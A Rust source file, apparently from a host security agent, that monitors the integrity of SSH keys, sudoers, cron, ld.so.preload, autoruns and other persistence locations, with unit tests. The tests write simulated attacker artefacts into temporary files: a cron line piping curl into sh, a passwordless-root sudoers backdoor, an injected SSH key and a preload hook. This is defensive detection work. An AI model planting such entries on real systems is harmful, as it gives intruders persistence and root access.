//! File integrity monitoring: SHA-256 baselines of security-critical files,
//! directories (persistence locations) and user-defined canaries.

use crate::config::Config;
use crate::state::State;
use sha2::{Digest, Sha256};
use std::collections::BTreeSet;
use std::io::Read;
use std::path::{Path, PathBuf};
use tripvex_common::{Finding, Severity};

const MAX_HASH_BYTES: u64 = 64 * 1024 * 1024;
const MAX_DIR_ENTRIES: usize = 2000;
const ABSENT: &str = "absent";

#[derive(Clone, Debug)]
pub struct Watch {
    pub path: String,
    pub rule: &'static str,
    pub severity: Severity,
    pub what: &'static str,
}

fn w(path: &str, rule: &'static str, severity: Severity, what: &'static str) -> Watch {
    Watch {
        path: path.to_string(),
        rule,
        severity,
        what,
    }
}

/// Built-in watch list for the current OS.
pub fn default_watches() -> Vec<Watch> {
    use Severity::*;
    let mut v = Vec::new();
    if cfg!(target_os = "linux") {
        v.extend([
            w(
                "/etc/ld.so.preload",
                "fim.ld_preload",
                Critical,
                "dynamic linker preload (classic rootkit hook)",
            ),
            w(
                "/etc/ld.so.conf",
                "fim.ld_preload",
                High,
                "dynamic linker configuration",
            ),
            w(
                "/etc/ld.so.conf.d",
                "fim.ld_preload",
                High,
                "dynamic linker configuration",
            ),
            w(
                "/root/.ssh/authorized_keys",
                "fim.authorized_keys",
                Critical,
                "root SSH authorized keys",
            ),
            w(
                "/root/.ssh/authorized_keys2",
                "fim.authorized_keys",
                Critical,
                "root SSH authorized keys",
            ),
            w(
                "/home/*/.ssh/authorized_keys",
                "fim.authorized_keys",
                Critical,
                "user SSH authorized keys",
            ),
            w("/etc/passwd", "fim.passwd", Medium, "account database"),
            w("/etc/shadow", "fim.shadow", Medium, "password hashes"),
            w("/etc/group", "fim.passwd", Medium, "group database"),
            w("/etc/sudoers", "fim.sudoers", Critical, "sudo policy"),
            w("/etc/sudoers.d", "fim.sudoers", Critical, "sudo policy"),
            w(
                "/etc/ssh/sshd_config",
                "fim.sshd_config",
                High,
                "SSH daemon configuration",
            ),
            w(
                "/etc/ssh/sshd_config.d",
                "fim.sshd_config",
                High,
                "SSH daemon configuration",
            ),
            w("/etc/pam.d", "fim.pam", High, "PAM authentication stack"),
            w("/etc/crontab", "fim.cron", Medium, "system crontab"),
            w("/etc/cron.d", "fim.cron", Medium, "cron jobs"),
            w("/var/spool/cron", "fim.cron", Medium, "user crontabs"),
            w(
                "/var/spool/cron/crontabs",
                "fim.cron",
                Medium,
                "user crontabs",
            ),
            w(
                "/etc/systemd/system",
                "fim.systemd_unit",
                Medium,
                "systemd units",
            ),
            w("/etc/init.d", "fim.init", Medium, "init scripts"),
            w("/etc/rc.local", "fim.init", Medium, "boot script"),
            w(
                "/etc/profile",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/profile.d",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/bash.bashrc",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/bashrc",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w("/etc/hosts", "fim.hosts", Low, "hosts file"),
        ]);
        for bin in [
            "sshd", "sudo", "su", "login", "passwd", "bash", "sh", "ps", "netstat", "ls",
        ] {
            for dir in ["/bin", "/sbin", "/usr/bin", "/usr/sbin"] {
                v.push(Watch {
                    path: format!("{}/{}", dir, bin),
                    rule: "fim.system_binary",
                    severity: High,
                    what: "system binary (trojaned binaries hide intruders)",
                });
            }
        }
    } else if cfg!(target_os = "macos") {
        v.extend([
            w("/etc/sudoers", "fim.sudoers", Critical, "sudo policy"),
            w("/etc/sudoers.d", "fim.sudoers", Critical, "sudo policy"),
            w("/etc/pam.d", "fim.pam", High, "PAM authentication stack"),
            w(
                "/etc/ssh/sshd_config",
                "fim.sshd_config",
                High,
                "SSH daemon configuration",
            ),
            w(
                "/var/root/.ssh/authorized_keys",
                "fim.authorized_keys",
                Critical,
                "root SSH authorized keys",
            ),
            w(
                "/Users/*/.ssh/authorized_keys",
                "fim.authorized_keys",
                Critical,
                "user SSH authorized keys",
            ),
            w(
                "/Library/LaunchDaemons",
                "fim.launchd",
                Medium,
                "launch daemons (persistence)",
            ),
            w(
                "/Library/LaunchAgents",
                "fim.launchd",
                Medium,
                "launch agents (persistence)",
            ),
            w(
                "/Users/*/Library/LaunchAgents",
                "fim.launchd",
                Medium,
                "user launch agents (persistence)",
            ),
            w("/etc/hosts", "fim.hosts", Low, "hosts file"),
            w(
                "/etc/zshrc",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
            w(
                "/etc/profile",
                "fim.shell_profile",
                Medium,
                "system shell profile",
            ),
        ]);
    } else if cfg!(windows) {
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".to_string());
        let pd = std::env::var("ProgramData").unwrap_or_else(|_| r"C:\ProgramData".to_string());
        v.push(Watch {
            path: format!(r"{}\System32\drivers\etc\hosts", root),
            rule: "fim.hosts",
            severity: Low,
            what: "hosts file",
        });
        v.push(Watch {
            path: format!(r"{}\Microsoft\Windows\Start Menu\Programs\StartUp", pd),
            rule: "fim.startup",
            severity: High,
            what: "all-users startup folder (persistence)",
        });
        v.push(Watch {
            path: format!(r"{}\System32\Tasks", root),
            rule: "fim.scheduled_task",
            severity: Medium,
            what: "scheduled tasks (persistence)",
        });
        for bin in [
            "sethc.exe",
            "utilman.exe",
            "osk.exe",
            "magnify.exe",
            "narrator.exe",
        ] {
            v.push(Watch {
                path: format!(r"{}\System32\{}", root, bin),
                rule: "fim.accessibility_binary",
                severity: High,
                what: "accessibility binary (sticky-keys style logon backdoor)",
            });
        }
    }
    v
}

/// Commands whose output is fingerprinted like a file (Windows autoruns).
fn command_watches() -> Vec<(&'static str, Vec<&'static str>, &'static str)> {
    if cfg!(windows) {
        vec![
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run",
                ],
                "HKLM Run key",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce",
                ],
                "HKLM RunOnce key",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run",
                ],
                "HKLM Run key (32-bit)",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
                    "/v",
                    "Userinit",
                ],
                "Winlogon Userinit",
            ),
            (
                "reg",
                vec![
                    "query",
                    r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon",
                    "/v",
                    "Shell",
                ],
                "Winlogon Shell",
            ),
        ]
    } else {
        Vec::new()
    }
}

/// Expand a single `*` path component.
pub fn expand(pattern: &str) -> Vec<PathBuf> {
    let sep = if pattern.contains('\\') && !pattern.contains('/') {
        '\\'
    } else {
        '/'
    };
    let parts: Vec<&str> = pattern.split(sep).collect();
    let Some(idx) = parts.iter().position(|p| *p == "*") else {
        return vec![PathBuf::from(pattern)];
    };
    let head = parts[..idx].join(&sep.to_string());
    let head = if head.is_empty() {
        sep.to_string()
    } else {
        head
    };
    let tail = parts[idx + 1..].join(&sep.to_string());
    let mut out = Vec::new();
    if let Ok(rd) = std::fs::read_dir(&head) {
        for e in rd.flatten().take(MAX_DIR_ENTRIES) {
            let p = if tail.is_empty() {
                e.path()
            } else {
                e.path().join(&tail)
            };
            out.push(p);
        }
    }
    out.sort();
    out
}

/// Content fingerprint of one file, or `absent`.
pub fn fingerprint(path: &Path) -> String {
    let meta = match std::fs::metadata(path) {
        Ok(m) => m,
        Err(_) => return ABSENT.to_string(),
    };
    if meta.is_dir() {
        return "dir".to_string();
    }
    if meta.len() > MAX_HASH_BYTES {
        let mtime = meta
            .modified()
            .ok()
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| d.as_secs())
            .unwrap_or(0);
        return format!("big:{}:{}", meta.len(), mtime);
    }
    let mut f = match std::fs::File::open(path) {
        Ok(f) => f,
        Err(e) => return format!("unreadable:{:?}", e.kind()),
    };
    let mut h = Sha256::new();
    let mut buf = [0u8; 65536];
    loop {
        match f.read(&mut buf) {
            Ok(0) => break,
            Ok(n) => h.update(&buf[..n]),
            Err(e) => return format!("unreadable:{:?}", e.kind()),
        }
    }
    format!(
        "{}{}",
        tripvex_common::hex(&h.finalize()),
        meta_suffix(&meta)
    )
}

/// "|m=<mode>|u=<uid>|g=<gid>" on Unix: a setuid bit or a new owner is as
/// much a change as new content. Empty elsewhere.
fn meta_suffix(meta: &std::fs::Metadata) -> String {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        format!("|m={:o}|u={}|g={}", meta.mode(), meta.uid(), meta.gid())
    }
    #[cfg(not(unix))]
    {
        let _ = meta;
        String::new()
    }
}

/// (content, mode/owner) parts of a fingerprint.
fn split_fp(fp: &str) -> (&str, &str) {
    fp.split_once('|').unwrap_or((fp, ""))
}

/// Mode from a fingerprint's metadata part.
fn mode_of(meta: &str) -> Option<u32> {
    meta.split('|')
        .find_map(|p| p.strip_prefix("m="))
        .and_then(|m| u32::from_str_radix(m, 8).ok())
}

fn change(old: &str, new: &str) -> String {
    if old == ABSENT {
        return "created".into();
    }
    if new == ABSENT {
        return "deleted".into();
    }
    let ((oc, om), (nc, nm)) = (split_fp(old), split_fp(new));
    if oc == nc && om != nm {
        let (a, b) = (mode_of(om).unwrap_or(0), mode_of(nm).unwrap_or(0));
        let special = |m: u32| m & 0o6000 != 0;
        return if special(b) && !special(a) {
            format!(
                "made setuid/setgid (mode {:o} -> {:o})",
                a & 0o7777,
                b & 0o7777
            )
        } else if a != b {
            format!(
                "permissions changed (mode {:o} -> {:o})",
                a & 0o7777,
                b & 0o7777
            )
        } else {
            "owner changed".into()
        };
    }
    "modified".into()
}

fn finding(wt: &Watch, path: &str, old: &str, new: &str) -> Finding {
    let ch = change(old, new);
    let ch = ch.as_str();
    Finding::new(wt.rule, wt.severity, format!("{} {}: {}", wt.what, ch, path))
        .key(format!("{}|{}", path, new))
        .detail(format!(
            "The {} at {} was {} since the last check. Unexpected changes here are a common sign of persistence or privilege escalation.",
            wt.what, path, ch
        ))
        .ev("path", path)
        .ev("change", ch)
        .ev("old_sha256", split_fp(old).0)
        .ev("new_sha256", split_fp(new).0)
        .ev("old_mode", mode_of(split_fp(old).1).map(|m| format!("{:o}", m & 0o7777)).unwrap_or_default())
        .ev("new_mode", mode_of(split_fp(new).1).map(|m| format!("{:o}", m & 0o7777)).unwrap_or_default())
}

pub struct Fim {
    watches: Vec<Watch>,
    canaries: Vec<Watch>,
}

impl Fim {
    pub fn new(cfg: &Config) -> Fim {
        let mut watches = if cfg.watch.disable_defaults {
            Vec::new()
        } else {
            default_watches()
        };
        for f in &cfg.watch.files {
            watches.push(Watch {
                path: f.clone(),
                rule: "fim.watched",
                severity: Severity::High,
                what: "watched path",
            });
        }
        let canaries = cfg
            .watch
            .canaries
            .iter()
            .map(|f| Watch {
                path: f.clone(),
                rule: "canary.tripped",
                severity: Severity::Critical,
                what: "canary",
            })
            .collect();
        Fim { watches, canaries }
    }

    /// Canaries are cheap and checked on every pass.
    pub fn scan_canaries(&self, state: &mut State) -> Vec<Finding> {
        let mut out = Vec::new();
        for wt in &self.canaries {
            check_watch(wt, state, &mut out);
        }
        out
    }

    pub fn scan(&self, state: &mut State) -> Vec<Finding> {
        let mut out = Vec::new();
        for wt in &self.watches {
            check_watch(wt, state, &mut out);
        }
        for (prog, args, what) in command_watches() {
            let key = format!("cmd:{} {}", prog, args.join(" "));
            let Some(o) = crate::util::run_cmd(prog, &args, std::time::Duration::from_secs(10))
            else {
                continue;
            };
            let new = if o.ok {
                tripvex_common::sha256_hex(o.stdout.as_bytes())
            } else {
                ABSENT.to_string()
            };
            match state.files.get(&key).cloned() {
                Some(old) if old != new => {
                    out.push(
                        Finding::new("persist.run_key", Severity::High, format!("{} changed", what))
                            .key(format!("{}|{}", key, new))
                            .detail(format!(
                                "The autorun location '{}' changed. Programs listed there start automatically; attackers use it for persistence.",
                                what
                            ))
                            .ev("query", &key[4..])
                            .ev("current", crate::util::clip(o.stdout.trim(), 1500)),
                    );
                    state.files.insert(key, new);
                    state.touch();
                }
                Some(_) => {}
                None => {
                    state.files.insert(key, new);
                    state.touch();
                }
            }
        }
        out
    }
}

fn check_watch(wt: &Watch, state: &mut State, out: &mut Vec<Finding>) {
    for path in expand(&wt.path) {
        if path.is_dir() {
            check_dir(wt, &path, state, out);
        } else {
            check_file(wt, &path, state, out);
        }
    }
}

fn check_file(wt: &Watch, path: &Path, state: &mut State, out: &mut Vec<Finding>) {
    let key = path.to_string_lossy().to_string();
    let new = fingerprint(path);
    match state.files.get(&key) {
        // Stored by an older agent without mode and owner: same content
        // means unchanged. Upgrade it silently instead of alerting on every
        // watched file after an upgrade.
        Some(old) if !old.contains('|') && new.contains('|') && split_fp(&new).0 == old => {
            state.files.insert(key, new);
            state.touch();
        }
        Some(old) if *old != new => {
            out.push(finding(wt, &key, old, &new));
            state.files.insert(key, new);
            state.touch();
        }
        Some(_) => {}
        None => {
            // First sight of this path: learn it.
            state.files.insert(key, new);
            state.touch();
        }
    }
}

fn check_dir(wt: &Watch, dir: &Path, state: &mut State, out: &mut Vec<Finding>) {
    let dir_key = dir.to_string_lossy().to_string();
    // A watched directory that did not exist when the baseline was taken
    // was recorded as an absent file. Everything in it now is new: an
    // attacker creating /etc/sudoers.d must not be learned silently.
    let appeared = state.files.get(&dir_key).is_some_and(|v| v == ABSENT);
    if appeared {
        state.files.remove(&dir_key);
        state.dirs.insert(dir_key.clone());
        state.touch();
    }
    let learned = state.dirs.contains(&dir_key);
    let mut present = BTreeSet::new();
    if let Ok(rd) = std::fs::read_dir(dir) {
        for e in rd.flatten().take(MAX_DIR_ENTRIES) {
            let p = e.path();
            let key = p.to_string_lossy().to_string();
            let new = fingerprint(&p);
            present.insert(key.clone());
            match state.files.get(&key) {
                Some(old) if *old != new => {
                    out.push(finding(wt, &key, old, &new));
                    state.files.insert(key, new);
                    state.touch();
                }
                Some(_) => {}
                None => {
                    if learned {
                        out.push(finding(wt, &key, ABSENT, &new));
                    }
                    state.files.insert(key, new);
                    state.touch();
                }
            }
        }
    }
    if !learned {
        state.dirs.insert(dir_key);
        state.touch();
        return;
    }
    // Entries that vanished from a learned directory.
    let gone: Vec<String> = state
        .files
        .iter()
        .filter(|(k, v)| {
            v.as_str() != ABSENT
                && Path::new(k.as_str()).parent() == Some(dir)
                && !present.contains(k.as_str())
        })
        .map(|(k, _)| k.clone())
        .collect();
    for key in gone {
        let old = state.files.remove(&key).unwrap_or_default();
        out.push(finding(wt, &key, &old, ABSENT));
        state.touch();
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmpdir(name: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("tw-fim-{}-{}", name, std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn file_lifecycle() {
        let d = tmpdir("file");
        let f = d.join("canary.txt");
        std::fs::write(&f, "v1").unwrap();
        let wt = Watch {
            path: f.to_string_lossy().to_string(),
            rule: "canary.tripped",
            severity: Severity::Critical,
            what: "canary",
        };
        let mut st = State::default();
        let mut out = Vec::new();
        check_watch(&wt, &mut st, &mut out);
        assert!(out.is_empty(), "first pass only learns");
        check_watch(&wt, &mut st, &mut out);
        assert!(out.is_empty(), "unchanged file is quiet");
        std::fs::write(&f, "v2").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "modified");
        std::fs::remove_file(&f).unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out[1].evidence["change"], "deleted");
        std::fs::write(&f, "v3").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out[2].evidence["change"], "created");
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 3, "each change alerts once");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn dir_lifecycle() {
        let d = tmpdir("dir");
        std::fs::write(d.join("a"), "1").unwrap();
        let wt = Watch {
            path: d.to_string_lossy().to_string(),
            rule: "fim.cron",
            severity: Severity::Medium,
            what: "cron jobs",
        };
        let mut st = State::default();
        let mut out = Vec::new();
        check_watch(&wt, &mut st, &mut out);
        assert!(out.is_empty());
        std::fs::write(d.join("evil"), "* * * * * root sh").unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "created");
        std::fs::remove_file(d.join("a")).unwrap();
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 2);
        assert_eq!(out[1].evidence["change"], "deleted");
        check_watch(&wt, &mut st, &mut out);
        assert_eq!(out.len(), 2);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn glob_expansion() {
        let d = tmpdir("glob");
        std::fs::create_dir_all(d.join("alice/.ssh")).unwrap();
        std::fs::create_dir_all(d.join("bob/.ssh")).unwrap();
        let pat = format!("{}/*/.ssh/authorized_keys", d.to_string_lossy());
        let got = expand(&pat);
        assert_eq!(got.len(), 2);
        assert!(got[0].ends_with("alice/.ssh/authorized_keys"));
        assert_eq!(expand("/etc/passwd"), vec![PathBuf::from("/etc/passwd")]);
        let _ = std::fs::remove_dir_all(&d);
    }

    fn watch(path: &Path, rule: &'static str, severity: Severity) -> Watch {
        Watch {
            path: path.to_string_lossy().to_string(),
            rule,
            severity,
            what: "test path",
        }
    }
    fn pass(wt: &Watch, st: &mut State) -> Vec<Finding> {
        let mut out = Vec::new();
        check_watch(wt, st, &mut out);
        out
    }
    fn fim_for(files: Vec<String>, canaries: Vec<String>) -> Fim {
        let mut cfg = Config::default();
        cfg.watch.disable_defaults = true;
        cfg.watch.files = files;
        cfg.watch.canaries = canaries;
        Fim::new(&cfg)
    }

    #[test]
    fn baseline_pass_is_quiet_then_changes_alert() {
        let d = tmpdir("baseline");
        std::fs::write(d.join("sshd_config"), "PermitRootLogin no\n").unwrap();
        std::fs::create_dir_all(d.join("cron.d")).unwrap();
        std::fs::write(
            d.join("cron.d/backup"),
            "0 3 * * * root /usr/local/bin/backup\n",
        )
        .unwrap();
        std::fs::create_dir_all(d.join("home/alice/.ssh")).unwrap();
        std::fs::write(
            d.join("home/alice/.ssh/authorized_keys"),
            "ssh-ed25519 AAAA alice\n",
        )
        .unwrap();
        let ds = d.to_string_lossy().to_string();
        let fim = fim_for(
            vec![
                format!("{}/sshd_config", ds),
                format!("{}/cron.d", ds),
                format!("{}/home/*/.ssh/authorized_keys", ds),
            ],
            vec![],
        );
        let mut st = State::default();
        assert!(fim.scan(&mut st).is_empty(), "baseline pass only learns");
        assert!(fim.scan(&mut st).is_empty(), "nothing changed");
        assert!(st.dirs.contains(&format!("{}/cron.d", ds)));

        std::fs::write(d.join("sshd_config"), "PermitRootLogin yes\n").unwrap();
        std::fs::write(
            d.join("home/alice/.ssh/authorized_keys"),
            "ssh-ed25519 AAAA alice\nssh-rsa BBBB evil\n",
        )
        .unwrap();
        std::fs::write(d.join("cron.d/zz"), "* * * * * root curl x|sh\n").unwrap();
        let f = fim.scan(&mut st);
        assert_eq!(
            f.len(),
            3,
            "{:?}",
            f.iter().map(|f| &f.title).collect::<Vec<_>>()
        );
        for x in &f {
            assert_eq!(
                (x.rule.as_str(), x.severity),
                ("fim.watched", Severity::High)
            );
        }
        let change = |suffix: &str| {
            f.iter()
                .find(|x| x.evidence["path"].replace('\\', "/").ends_with(suffix))
                .map(|x| x.evidence["change"].clone())
                .unwrap()
        };
        assert_eq!(change("sshd_config"), "modified");
        assert_eq!(change("authorized_keys"), "modified");
        assert_eq!(change("cron.d/zz"), "created");
        assert!(fim.scan(&mut st).is_empty(), "each change alerts once");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn modification_evidence_and_key_track_the_content() {
        let d = tmpdir("evidence");
        let f = d.join("sudoers");
        std::fs::write(&f, "abc").unwrap();
        let wt = watch(&f, "fim.sudoers", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::write(&f, "abc\nmallory ALL=(ALL) NOPASSWD: ALL\n").unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        let x = &out[0];
        assert_eq!(
            (x.rule.as_str(), x.severity),
            ("fim.sudoers", Severity::Critical)
        );
        assert_eq!(
            x.evidence["old_sha256"],
            "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"
        );
        assert_eq!(x.evidence["new_sha256"], split_fp(&fingerprint(&f)).0);
        assert!(
            x.key.ends_with(&fingerprint(&f)),
            "dedup key is per content"
        );
        assert!(x.title.contains("modified"));
        // Reverting is a change too, with a different key.
        std::fs::write(&f, "abc").unwrap();
        let back = pass(&wt, &mut st);
        assert_eq!(back.len(), 1);
        assert_ne!(back[0].key, x.key);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn new_file_and_subdirectory_in_watched_dir() {
        let d = tmpdir("newfile");
        let wt = watch(&d, "fim.systemd_unit", Severity::Medium);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty(), "empty dir is learned");
        std::fs::write(d.join("evil.service"), "[Service]\nExecStart=/tmp/x\n").unwrap();
        std::fs::create_dir(d.join("multi-user.target.wants")).unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 2);
        for x in &out {
            assert_eq!(
                (x.rule.as_str(), x.severity),
                ("fim.systemd_unit", Severity::Medium)
            );
            assert_eq!(x.evidence["change"], "created");
            assert_eq!(x.evidence["old_sha256"], ABSENT);
        }
        let sub = out
            .iter()
            .find(|x| x.evidence["path"].ends_with("wants"))
            .unwrap();
        assert_eq!(sub.evidence["new_sha256"], "dir");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn deletion_in_watched_dir_with_trailing_slash() {
        let d = tmpdir("trailing");
        std::fs::write(d.join("a.conf"), "1").unwrap();
        std::fs::write(d.join("b.conf"), "2").unwrap();
        let wt = Watch {
            path: format!("{}/", d.to_string_lossy()),
            rule: "fim.pam",
            severity: Severity::High,
            what: "PAM",
        };
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::remove_file(d.join("b.conf")).unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "deleted");
        assert!(out[0].evidence["path"].ends_with("b.conf"));
        assert_eq!(out[0].evidence["new_sha256"], ABSENT);
        assert!(
            !st.files.keys().any(|k| k.ends_with("b.conf")),
            "forgotten after reporting"
        );
        assert!(pass(&wt, &mut st).is_empty());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn watched_dir_created_after_baseline_reports_its_contents() {
        let d = tmpdir("appears");
        let sudoers_d = d.join("sudoers.d");
        let wt = watch(&sudoers_d, "fim.sudoers", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty(), "absent at baseline");
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::create_dir(&sudoers_d).unwrap();
        std::fs::write(
            sudoers_d.join("99-backdoor"),
            "mallory ALL=(ALL) NOPASSWD: ALL\n",
        )
        .unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(
            out.len(),
            1,
            "a new directory's contents are not learned silently"
        );
        assert_eq!(
            (out[0].rule.as_str(), out[0].severity),
            ("fim.sudoers", Severity::Critical)
        );
        assert_eq!(out[0].evidence["change"], "created");
        assert!(pass(&wt, &mut st).is_empty());
        // From now on it is a learned directory.
        std::fs::remove_file(sudoers_d.join("99-backdoor")).unwrap();
        assert_eq!(pass(&wt, &mut st)[0].evidence["change"], "deleted");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn glob_picks_up_keys_created_for_existing_users() {
        let d = tmpdir("globkeys");
        std::fs::create_dir_all(d.join("alice/.ssh")).unwrap();
        std::fs::create_dir_all(d.join("bob")).unwrap();
        std::fs::write(d.join("alice/.ssh/authorized_keys"), "k1").unwrap();
        let wt = Watch {
            path: format!("{}/*/.ssh/authorized_keys", d.to_string_lossy()),
            rule: "fim.authorized_keys",
            severity: Severity::Critical,
            what: "user SSH authorized keys",
        };
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::create_dir_all(d.join("bob/.ssh")).unwrap();
        std::fs::write(d.join("bob/.ssh/authorized_keys"), "attacker key").unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "created");
        assert!(out[0].evidence["path"].contains("bob"));
        assert_eq!(out[0].severity, Severity::Critical);
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn permission_change_that_blocks_reading_is_a_modification() {
        use std::os::unix::fs::PermissionsExt;
        let d = tmpdir("perm");
        let f = d.join("shadow");
        std::fs::write(&f, "root:*:19000:0:99999:7:::\n").unwrap();
        let wt = watch(&f, "fim.shadow", Severity::Medium);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o000)).unwrap();
        // SAFETY: geteuid has no preconditions.
        let root = unsafe { libc::geteuid() } == 0;
        let out = pass(&wt, &mut st);
        if root {
            assert!(out.is_empty(), "root still reads the same content");
        } else {
            assert_eq!(out.len(), 1);
            assert_eq!(
                (out[0].rule.as_str(), out[0].severity),
                ("fim.shadow", Severity::Medium)
            );
            assert_eq!(out[0].evidence["change"], "modified");
            assert_eq!(out[0].evidence["new_sha256"], "unreadable:PermissionDenied");
        }
        std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o600)).unwrap();
        let back = pass(&wt, &mut st);
        assert_eq!(
            back.len(),
            usize::from(!root),
            "readable again: one more change"
        );
        let _ = std::fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn symlink_swap_is_a_modification() {
        let d = tmpdir("symlink");
        let f = d.join("ld.so.preload");
        std::fs::write(&f, "").unwrap();
        std::fs::write(d.join("evil"), "/tmp/libevil.so\n").unwrap();
        let wt = watch(&f, "fim.ld_preload", Severity::Critical);
        let mut st = State::default();
        assert!(pass(&wt, &mut st).is_empty());
        std::fs::remove_file(&f).unwrap();
        std::os::unix::fs::symlink(d.join("evil"), &f).unwrap();
        let out = pass(&wt, &mut st);
        assert_eq!(out.len(), 1);
        assert_eq!(out[0].evidence["change"], "modified");
        // A dangling link reads as absent.
        std::fs::remove_file(d.join("evil")).unwrap();
        assert_eq!(pass(&wt, &mut st)[0].evidence["change"], "deleted");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn canaries_are_separate_and_critical() {
        let d = tmpdir("canary");
        let c = d.join("passwords.xlsx");
        let w = d.join("watched.conf");
        std::fs::write(&c, "decoy").unwrap();
        std::fs::write(&w, "x").unwrap();
        let fim = fim_for(
            vec![w.to_string_lossy().to_string()],
            vec![c.to_string_lossy().to_string()],
        );
        let mut st = State::default();
        assert!(fim.scan_canaries(&mut st).is_empty());
        assert!(fim.scan(&mut st).is_empty());
        std::fs::write(&c, "opened and saved").unwrap();
        std::fs::write(&w, "y").unwrap();
        let can = fim.scan_canaries(&mut st);
        assert_eq!(can.len(), 1, "canary pass ignores ordinary watches");
        assert_eq!(
            (can[0].rule.as_str(), can[0].severity),
            ("canary.tripped", Severity::Critical)
        );
        let reg = fim.scan(&mut st);
        assert_eq!(reg.len(), 1, "full pass ignores canaries");
        assert_eq!(reg[0].rule, "fim.watched");
        std::fs::remove_file(&c).unwrap();
        assert_eq!(fim.scan_canaries(&mut st)[0].evidence["change"], "deleted");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn default_watches_can_be_disabled() {
        let cfg = Config::default();
        let with = Fim::new(&cfg);
        assert_eq!(with.watches.len(), default_watches().len());
        let without = fim_for(vec!["/x".into()], vec![]);
        assert_eq!(without.watches.len(), 1);
        assert!(without.canaries.is_empty());
        if cfg!(any(target_os = "linux", target_os = "macos")) {
            let d = default_watches();
            let rule = |path: &str| {
                d.iter()
                    .find(|w| w.path == path)
                    .map(|w| (w.rule, w.severity))
            };
            assert_eq!(
                rule("/etc/sudoers"),
                Some(("fim.sudoers", Severity::Critical))
            );
            assert!(d
                .iter()
                .filter(|w| w.rule == "fim.authorized_keys")
                .all(|w| w.severity == Severity::Critical
                    && (w.path.ends_with("authorized_keys")
                        || w.path.ends_with("authorized_keys2"))));
        }
    }

    #[test]
    fn expand_globs() {
        let d = tmpdir("expand");
        for u in ["carol", "alice", "bob"] {
            std::fs::create_dir_all(d.join(u)).unwrap();
        }
        let ds = d.to_string_lossy().to_string();
        // A trailing "*" lists the directory, sorted.
        let got = expand(&format!("{}/*", ds));
        let names: Vec<_> = got
            .iter()
            .map(|p| p.file_name().unwrap().to_string_lossy().to_string())
            .collect();
        assert_eq!(names, vec!["alice", "bob", "carol"]);
        // Paths below the glob need not exist; they are checked as absent.
        let got = expand(&format!("{}/*/.ssh/authorized_keys", ds));
        assert_eq!(got.len(), 3);
        assert!(got.iter().all(|p| !p.exists()));
        // Only a whole "*" component is a glob; only the first one expands.
        assert_eq!(
            expand(&format!("{}/*.conf", ds)),
            vec![PathBuf::from(format!("{}/*.conf", ds))]
        );
        let two = expand(&format!("{}/*/x/*/y", ds));
        assert_eq!(two.len(), 3);
        assert!(two[0].ends_with("alice/x/*/y"));
        // A glob under a missing directory expands to nothing.
        assert!(expand(&format!("{}/missing/*/k", ds)).is_empty());
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn expand_caps_huge_directories() {
        let d = tmpdir("cap");
        for i in 0..(MAX_DIR_ENTRIES + 5) {
